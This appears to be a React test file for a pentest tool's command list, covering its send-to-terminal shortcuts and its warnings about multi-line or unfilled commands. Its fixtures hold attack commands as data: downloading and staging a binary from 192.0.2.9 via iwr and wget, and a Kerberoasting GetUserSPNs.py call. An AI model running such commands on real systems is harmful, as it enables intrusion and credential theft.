import { act, render, screen } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { MemoryRouter } from "react-router";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { CommandList } from "../../../features/checklist/CommandList/CommandList";
import { commandText } from "../../../features/commands/filledCommand";
import { Terminal } from "@xterm/xterm";
import { bracketedPaste, forgetBracketedPaste, trackBracketedPaste } from "../../../features/terminal/bracketedPaste";
import { TerminalEngagementContext } from "../../../features/terminal/sendToTerminal";
import { useTerminalPanelStore } from "../../../features/terminal/useTerminalPanelStore";
import { matches, setOs, SHORTCUTS } from "../../../lib/shortcuts";
import { TooltipProvider } from "../../../ui";
import { usePageShortcutsStore } from "../../../ui/pageShortcuts";

const CMD = commandText({ id: "c1", title: "Fetch it", text: "iwr -Uri http://192.0.2.9/zz.exe -OutFile zz.exe" });

function list({ terminal = true, commands = [CMD] }: { terminal?: boolean; commands?: typeof CMD[] } = {}) {
  const inner = <CommandList commands={commands} />;
  return render(
    <TooltipProvider>
      <MemoryRouter>
        {terminal ? <TerminalEngagementContext value="e1">{inner}</TerminalEngagementContext> : inner}
      </MemoryRouter>
    </TooltipProvider>,
  );
}

const groups = () => usePageShortcutsStore.getState().surfaces.map((g) => g.title);

beforeEach(() => {
  setOs("mac");
  usePageShortcutsStore.setState({ surfaces: [] });
});
afterEach(() => vi.restoreAllMocks());

describe("CommandList Send to terminal (RAV-89)", () => {
  it("⌘↵ in a block sends its command, and the page lists the key under Command blocks while the list is shown", async () => {
    const send = vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    const user = userEvent.setup();
    const view = list();
    expect(usePageShortcutsStore.getState().surfaces).toEqual([
      expect.objectContaining({ title: "Command blocks", hints: [expect.objectContaining({ keys: SHORTCUTS.sendToTerminal })] }),
    ]);
    act(() => screen.getByRole("button", { name: "Copy command: Fetch it" }).focus());
    await user.keyboard("{Meta>}{Enter}{/Meta}");
    expect(send).toHaveBeenCalledWith("e1", null, CMD.copied);
    view.unmount();
    expect(groups()).toEqual([]);
  });

  it("without a terminal panel there is no Send and no key listed", () => {
    list({ terminal: false });
    expect(screen.queryByRole("button", { name: /^Send to terminal/ })).toBeNull();
    expect(groups()).toEqual([]);
  });

  it("several lists on a page list the key once", () => {
    vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    list();
    list();
    expect(groups()).toEqual(["Command blocks"]);
  });
});

describe("CommandList Send to terminal, multi-line into a shell without bracketed paste (RAV-157)", () => {
  const MULTI = commandText({ id: "c2", title: "Stage it", text: "cd /tmp\nwget http://192.0.2.9/zz\nchmod +x zz" });
  let term: Terminal;
  let tracked: { dispose: () => void };

  /** The shell in the focused pane (session s1) writes `data`; resolves once xterm.js has parsed it. */
  const shell = (data: string) => new Promise<void>((resolve) => {
    const d = term.onWriteParsed(() => {
      d.dispose();
      resolve();
    });
    term.write(data);
  });

  beforeEach(() => {
    term = new Terminal({ allowProposedApi: true });
    tracked = trackBracketedPaste(term, "s1");
    useTerminalPanelStore.setState({
      byEngagement: { e1: { sessions: [], selected: "s1", split: null, focused: "main", loaded: true, error: null } },
    });
  });
  afterEach(() => {
    tracked.dispose();
    term.dispose();
    forgetBracketedPaste("s1");
    useTerminalPanelStore.setState({ byEngagement: {} });
  });

  const sendButton = (title: string) => screen.getByRole("button", { name: `Send to terminal: ${title}` });

  it("bracketed paste off: the first Send types nothing and warns; a second sends it", async () => {
    await shell("\x1b[?2004l");
    expect(bracketedPaste("s1")).toBe(false);
    const send = vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    const user = userEvent.setup();
    list({ commands: [MULTI] });
    await user.click(sendButton("Stage it"));
    expect(send).not.toHaveBeenCalled();
    expect(screen.getByRole("status")).toHaveTextContent("3 lines, and this shell would run each as it arrives. Press ⌘↵ again to send anyway");
    expect(screen.getByRole("status")).toHaveClass("command-list__status--warn");
    act(() => sendButton("Stage it").focus());
    await user.keyboard("{Meta>}{Enter}{/Meta}");
    expect(send).toHaveBeenCalledExactlyOnceWith("e1", null, MULTI.copied);
    expect(screen.queryByRole("status")).toBeNull();
  });

  it("names the Linux chord on Linux", async () => {
    setOs("linux");
    await shell("\x1b[?2004l");
    vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    const user = userEvent.setup();
    list({ commands: [MULTI] });
    await user.click(sendButton("Stage it"));
    expect(screen.getByRole("status")).toHaveTextContent("Press Ctrl+Enter again to send anyway");
  });

  it("bracketed paste on: a multi-line command sends on the first press", async () => {
    await shell("\x1b[?2004h$ ");
    const send = vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    const user = userEvent.setup();
    list({ commands: [MULTI] });
    await user.click(sendButton("Stage it"));
    expect(send).toHaveBeenCalledExactlyOnceWith("e1", null, MULTI.copied);
    expect(screen.queryByRole("status")).toBeNull();
  });

  it("bracketed paste off: a single-line command sends on the first press", async () => {
    await shell("\x1b[?2004l");
    const send = vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    const user = userEvent.setup();
    list();
    await user.click(sendButton("Fetch it"));
    expect(send).toHaveBeenCalledExactlyOnceWith("e1", null, CMD.copied);
  });

  it("checks the mode at each press: a shell that turned bracketed paste on since sends at once", async () => {
    await shell("\x1b[?2004l");
    const send = vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    const user = userEvent.setup();
    list({ commands: [MULTI, CMD] });
    await user.click(sendButton("Stage it"));
    expect(send).not.toHaveBeenCalled();
    // Another block's Send drops the hold-back, so this block's next Send checks again.
    await user.click(sendButton("Fetch it"));
    await user.click(sendButton("Stage it"));
    expect(send).toHaveBeenCalledTimes(1);
    await shell("\x1b[?2004h$ ");
    await user.click(sendButton("Fetch it"));
    await user.click(sendButton("Stage it"));
    expect(send).toHaveBeenLastCalledWith("e1", null, MULTI.copied);
  });

  it("a freshly opened session whose pane has read no output yet: holds back, saying the shell may run each line", async () => {
    const send = vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    const user = userEvent.setup();
    list({ commands: [MULTI] });
    expect(bracketedPaste("s1")).toBeNull();
    await user.click(sendButton("Stage it"));
    expect(send).not.toHaveBeenCalled();
    expect(screen.getByRole("status")).toHaveTextContent("3 lines, and this shell may run each as it arrives. Press ⌘↵ again to send anyway");
    await user.click(sendButton("Stage it"));
    expect(send).toHaveBeenCalledExactlyOnceWith("e1", null, MULTI.copied);
  });

  it("no session open, so Send would open one: holds back first; the second press opens it and sends", async () => {
    useTerminalPanelStore.setState({ byEngagement: {} });
    const send = vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    const user = userEvent.setup();
    list({ commands: [MULTI] });
    await user.click(sendButton("Stage it"));
    expect(send).not.toHaveBeenCalled();
    expect(screen.getByRole("status")).toHaveTextContent("3 lines, and this shell may run each as it arrives");
    await user.click(sendButton("Stage it"));
    expect(send).toHaveBeenCalledExactlyOnceWith("e1", null, MULTI.copied);
  });

  it("no session open: a single-line command sends on the first press", async () => {
    useTerminalPanelStore.setState({ byEngagement: {} });
    const send = vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    const user = userEvent.setup();
    list();
    await user.click(sendButton("Fetch it"));
    expect(send).toHaveBeenCalledExactlyOnceWith("e1", null, CMD.copied);
  });

  it("a Copy drops the hold-back: the next Send warns again", async () => {
    await shell("\x1b[?2004l");
    vi.spyOn(navigator.clipboard, "writeText").mockResolvedValue();
    const send = vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    const user = userEvent.setup();
    list({ commands: [MULTI] });
    await user.click(sendButton("Stage it"));
    await user.click(screen.getByRole("button", { name: "Copy command: Stage it" }));
    await user.click(sendButton("Stage it"));
    expect(send).not.toHaveBeenCalled();
    expect(screen.getByRole("status")).toHaveTextContent("3 lines");
  });
});

describe("CommandList Send to terminal, unfilled placeholders (RAV-156)", () => {
  const DC = commandText({ id: "c3", title: "Kerberoast", text: "GetUserSPNs.py corp.local/alice -dc-ip {DC_IP}", unresolved: ["DC_IP"] });
  const sendButton = (title: string) => screen.getByRole("button", { name: `Send to terminal: ${title}` });

  /** A list with a fill field for DC_IP beside it, which the guard sends focus to; `page` stands in a page's own ⌘↵. */
  function withField(commands: typeof CMD[], page = vi.fn()) {
    const onPage = (e: KeyboardEvent) => {
      if (!e.defaultPrevented && matches(SHORTCUTS.copyAndLog, e)) page();
    };
    window.addEventListener("keydown", onPage);
    const view = render(
      <TooltipProvider>
        <MemoryRouter>
          <TerminalEngagementContext value="e1">
            <input aria-label="DC_IP" />
            <CommandList commands={commands} focusToken={(t) => screen.getByRole("textbox", { name: t }).focus()} />
          </TerminalEngagementContext>
        </MemoryRouter>
      </TooltipProvider>,
    );
    return { ...view, page, done: () => window.removeEventListener("keydown", onPage) };
  }

  it("the first Send types nothing, focuses the field and says so; a second Send types the command, without Enter", async () => {
    const send = vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    const user = userEvent.setup();
    const { done } = withField([DC]);
    await user.click(sendButton("Kerberoast"));
    expect(send).not.toHaveBeenCalled();
    expect(screen.getByRole("textbox", { name: "DC_IP" })).toHaveFocus();
    expect(screen.getByRole("status")).toHaveTextContent("{DC_IP} not filled. Press ⌘↵ again to send anyway");
    expect(screen.getByRole("status")).toHaveClass("command-list__status--warn");
    await user.click(sendButton("Kerberoast"));
    expect(send).toHaveBeenCalledExactlyOnceWith("e1", null, DC.copied);
    expect(DC.copied.endsWith("\n")).toBe(false);
    expect(screen.queryByRole("status")).toBeNull();
    done();
  });

  it("⌘↵ in the field the guard focused is the second press, ahead of the page's own ⌘↵", async () => {
    const send = vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    const user = userEvent.setup();
    const { page, done } = withField([DC]);
    act(() => screen.getByRole("button", { name: "Copy command: Kerberoast" }).focus());
    await user.keyboard("{Meta>}{Enter}{/Meta}");
    expect(send).not.toHaveBeenCalled();
    expect(screen.getByRole("textbox", { name: "DC_IP" })).toHaveFocus();
    await user.keyboard("{Meta>}{Enter}{/Meta}");
    expect(send).toHaveBeenCalledExactlyOnceWith("e1", null, DC.copied);
    expect(page).not.toHaveBeenCalled();
    // Sent: ⌘↵ in the field is the page's again.
    await user.keyboard("{Meta>}{Enter}{/Meta}");
    expect(send).toHaveBeenCalledTimes(1);
    expect(page).toHaveBeenCalledOnce();
    done();
  });

  it("a filled command sends on the first press", async () => {
    const send = vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    const user = userEvent.setup();
    const { done } = withField([CMD]);
    await user.click(sendButton("Fetch it"));
    expect(send).toHaveBeenCalledExactlyOnceWith("e1", null, CMD.copied);
    done();
  });

  it("filling the placeholder clears the hold-back: the hint goes, and the filled command sends at once", async () => {
    const send = vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    const user = userEvent.setup();
    const { rerender, done } = withField([DC]);
    await user.click(sendButton("Kerberoast"));
    const filled = commandText({ id: "c3", title: "Kerberoast", text: "GetUserSPNs.py corp.local/alice -dc-ip 10.10.10.1" });
    rerender(
      <TooltipProvider>
        <MemoryRouter>
          <TerminalEngagementContext value="e1">
            <input aria-label="DC_IP" />
            <CommandList commands={[filled]} />
          </TerminalEngagementContext>
        </MemoryRouter>
      </TooltipProvider>,
    );
    expect(screen.queryByRole("status")).toBeNull();
    await user.click(sendButton("Kerberoast"));
    expect(send).toHaveBeenCalledExactlyOnceWith("e1", null, filled.copied);
    done();
  });

  it("a held Copy does not let Send through, and Copy's own guard is unchanged", async () => {
    const write = vi.spyOn(navigator.clipboard, "writeText").mockResolvedValue();
    const send = vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    const user = userEvent.setup();
    const { done } = withField([DC]);
    const copy = () => screen.getByRole("button", { name: "Copy command: Kerberoast" });
    await user.click(copy());
    expect(screen.getByRole("status")).toHaveTextContent("{DC_IP} not filled. Press ↵ again to copy anyway");
    expect(screen.getByRole("textbox", { name: "DC_IP" })).toHaveFocus();
    await user.click(sendButton("Kerberoast"));
    expect(send).not.toHaveBeenCalled();
    expect(screen.getByRole("status")).toHaveTextContent("{DC_IP} not filled. Press ⌘↵ again to send anyway");
    await user.click(copy());
    expect(write).not.toHaveBeenCalled();
    await user.click(copy());
    expect(write).toHaveBeenCalledExactlyOnceWith(DC.copied);
    done();
  });

  it("an unfilled multi-line command into a shell without bracketed paste: held back for the placeholder, then the lines, then sent", async () => {
    const term = new Terminal({ allowProposedApi: true });
    const tracked = trackBracketedPaste(term, "s1");
    useTerminalPanelStore.setState({
      byEngagement: { e1: { sessions: [], selected: "s1", split: null, focused: "main", loaded: true, error: null } },
    });
    await new Promise<void>((resolve) => {
      const d = term.onWriteParsed(() => {
        d.dispose();
        resolve();
      });
      term.write("\x1b[?2004l");
    });
    const MULTI_DC = commandText({ id: "c4", title: "Two", text: "cd /tmp\nping {DC_IP}", unresolved: ["DC_IP"] });
    const send = vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    const user = userEvent.setup();
    const { done } = withField([MULTI_DC]);
    await user.click(sendButton("Two"));
    expect(screen.getByRole("status")).toHaveTextContent("{DC_IP} not filled. Press ⌘↵ again to send anyway");
    await user.click(sendButton("Two"));
    expect(screen.getByRole("status")).toHaveTextContent("2 lines, and this shell would run each as it arrives. Press ⌘↵ again to send anyway");
    expect(send).not.toHaveBeenCalled();
    await user.click(sendButton("Two"));
    expect(send).toHaveBeenCalledExactlyOnceWith("e1", null, MULTI_DC.copied);
    done();
    tracked.dispose();
    term.dispose();
    forgetBracketedPaste("s1");
    useTerminalPanelStore.setState({ byEngagement: {} });
  });
});
